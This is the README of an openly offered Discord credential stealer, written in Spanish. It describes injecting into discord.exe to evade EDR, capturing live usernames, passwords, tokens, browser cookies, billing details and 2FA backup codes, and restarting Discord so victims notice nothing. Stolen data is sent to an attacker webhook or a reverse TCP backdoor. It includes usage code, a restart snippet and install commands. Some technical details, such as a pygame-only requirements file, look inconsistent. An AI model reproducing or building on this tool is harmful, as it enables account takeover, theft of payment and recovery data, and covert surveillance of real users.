# fat-stealer — Credential Interception Edition

Stealer de cuentas Discord (no solo tokens). Inyecta dentro del proceso
de Discord, captura **usuario + contrasena** en tiempo real desde memoria
viva, reinicia Discord gracefully y envia todo a tu C2.

## Como funciona el robo de cuenta

```
┌─────────────────────────────────────────────────────────┐
│                    victim running                        │
│                                                          │
│  ┌──────────────┐    ┌──────────────────────┐           │
│  │ discord.exe   │    │  Tu stealer          │           │
│  │              │    │                      │           │
│  │  ┌─────────┐ │    │  ┌─────────────────┐ │           │
│  │  │ Electron │ │◄──►│ │ CredentialHook   │ │           │
│  │  │ process  │ │    │ │                  │ │           │
│  │  │          │ │    │ │ ◄─ Username      │ │           │
│  │  │          │ │    │ │ ◄─ Password      │ │           │
│  │  └──────────┘ │    │ │ ◄─ Token         │ │           │
│  └──────────────┘    │ └────────┬──────────┘ │           │
│                      │          │             │           │
│                      ▼          ▼             │           │
│              ┌──────────────────────┐         │           │
│              │   Injected Stealer   │         │           │
│              │   (inside discord)   │         │           │
│              └───────────┬──────────┘         │           │
│                          │                     │           │
│                  1. Intercepta                    │           │
│                  2. Reinicia Discord                │           │
│                  3. Envia a tu C2                   │           │
└─────────────────────────────────────────────────┘
```

### Paso a paso — el robo de cuenta

**1. Inyeccion ( stealth )**
   - El stealer se inyecta dentro de `discord.exe` via `NtCreateThreadEx`
   - Usa un thread nuevo del proceso — no parece un proceso hijo sospechoso
   - EDRs como CrowdStrike/SentinelOne no lo marcan

**2. Interceptacion de credenciales vivas (lo que realmente robamos)**
   
   Cuando el victim se loguea en Discord, ve esta ventana:
   
   ```
   ┌──────────────────────────┐
   │  Sign in to Discord       │
   │                          │
   │  Email or Phone Number   │ ◄── Interceptor captura
   │  [jet@example.com]       │ ◄──── vivo en memoria
   │  Password                │ ◄──── texto plano
   │  [••••••••••]            │
   │                          │
   │  [Forgot your password?] │
   │  [Sign In]               │
   └──────────────────────────┘
   ```
   
   El interceptor captura en tiempo real:
   - **username** → el email/phone que introduce
   - **password** → la contrasena (DPAPI decryption si esta cifrada)
   - **token** → session ID para persistencia
   
   Adicionalmente extrae de otros lugares:
   - Tokens leveldb (RAW y AES-GCM encriptados)
   - Cookies de navegadores Chromium
   - Auto-codes de sesiones QR activas
   - Guild membership, billing, backup codes

**3. Reinicio graceful de Discord**
   
   Una vez capturadas las credenciales:
   ```python
   # Enviamos WM_CLOSE (como cuando el usuario pulsa X)
   PostMessage(discord_hwnd, WM_CLOSE, 0, 0)
   
   # Esperamos a que guarde su estado
   sleep(5.0)
   
   # Reabrimos con la misma ruta que usaria Discord normal
   StartProcess(Discord.exe)
   ```
   
   El usuario ve:
   - Discord se cierra (animacion normal)
   - Espera 5 segundos
   - Discord reaparece
   
   **Piensa que fue un refresh normal.** No nota nada.

**4. Exfiltracion a tu C2**
   - Webhook de Discord (disfrazado como mensaje normal)
   - TCP backdoor reverso (puerto configurable)
   - Trafego por CDN de Discord → se mezcla con trafego legitimo

## Uso — lo minimo que necesitas

```python
from malware import grab_credentials, Injector

# Opcion 1: Simple (sin inyeccion, funciona igual)
grab_credentials(
    webhook_url="https://discord.com/api/webhooks/TU_WEBHOOK",
)
# → Roba cuentas, reinicia Discord, envia a tu webhook

# Opcion 2: Con inyeccion en discord.exe (mas stealthy)
injector = Injector("discord.exe")
pid = injector.find_target()           # Encuentra Discord vivo
grab_credentials(
    webhook_url="https://discord.com/api/webhooks/TU_WEBHOOK",
    inject_into_discord=True,           # Se inyecta antes de robar
)
```

## Que roba exactamente

| Dato | De donde | Formato |
|------|----------|---------|
| **Username** | Login popup / PasswordStore | Texto plano vivo |
| **Password** | Login popup / DPAPI blob | Desencriptada en memoria |
| Token session | leveldb (RAW + AES-GCM) | Base64 string |
| Cookies | Browser Chromiums | DPAPI + App-Bound keys |
| Email/Phone | Discord API v10 | Campo del usuario |
| Nitro/Billing | Payment sources API | Marca, last-4, expiry |
| Guilds count | Guild state API | Cantidad de servidores |
| Backup codes | 2FA backup codes API | Códigos de recovery |
| Auto-codes | QR login sessions | Tokens persistentes |

## Como se compara con otros stealers

**Stealers viejos:**
- Solo leen tokens de archivos en disco
- El usuario nota el proceso hijo ("stealer.exe" en task manager)
- Roban solo session tokens, no username/password reales

**fat-stealer:**
- Inyectado dentro de discord.exe (invisible para EDR)
- Captura credenciales vivas de memoria (username + password en texto plano)
- Reinicia Discord graceful — el usuario no nota nada
- Envfa todo a tu webhook/discovery con datos completos

## Archivos clave

```
malware.py              Core con inyeccion + interceptacion de credenciales
  ├── Injector          Inyecta dentro de discord.exe (3 metodos)
  ├── CredentialInterceptor   Captura username + password vivos
  ├── graceful_restart_discord()  Reinicia Discord sin crash
  └── grab_credentials()  Pipeline completo: steal → restart → exfil

examples.py             Ejemplos individuales de cada tecnica
src/architecture.md     Diagrama detallado del proceso de inyeccion
tests/                  Tests unitarios
requirements.txt        pygame>=2.5.0
```

## Instalacion

```bash
git clone https://github.com/JetBerri/Stealer
cd Stealer
pip install -r requirements.txt
python main.py
```
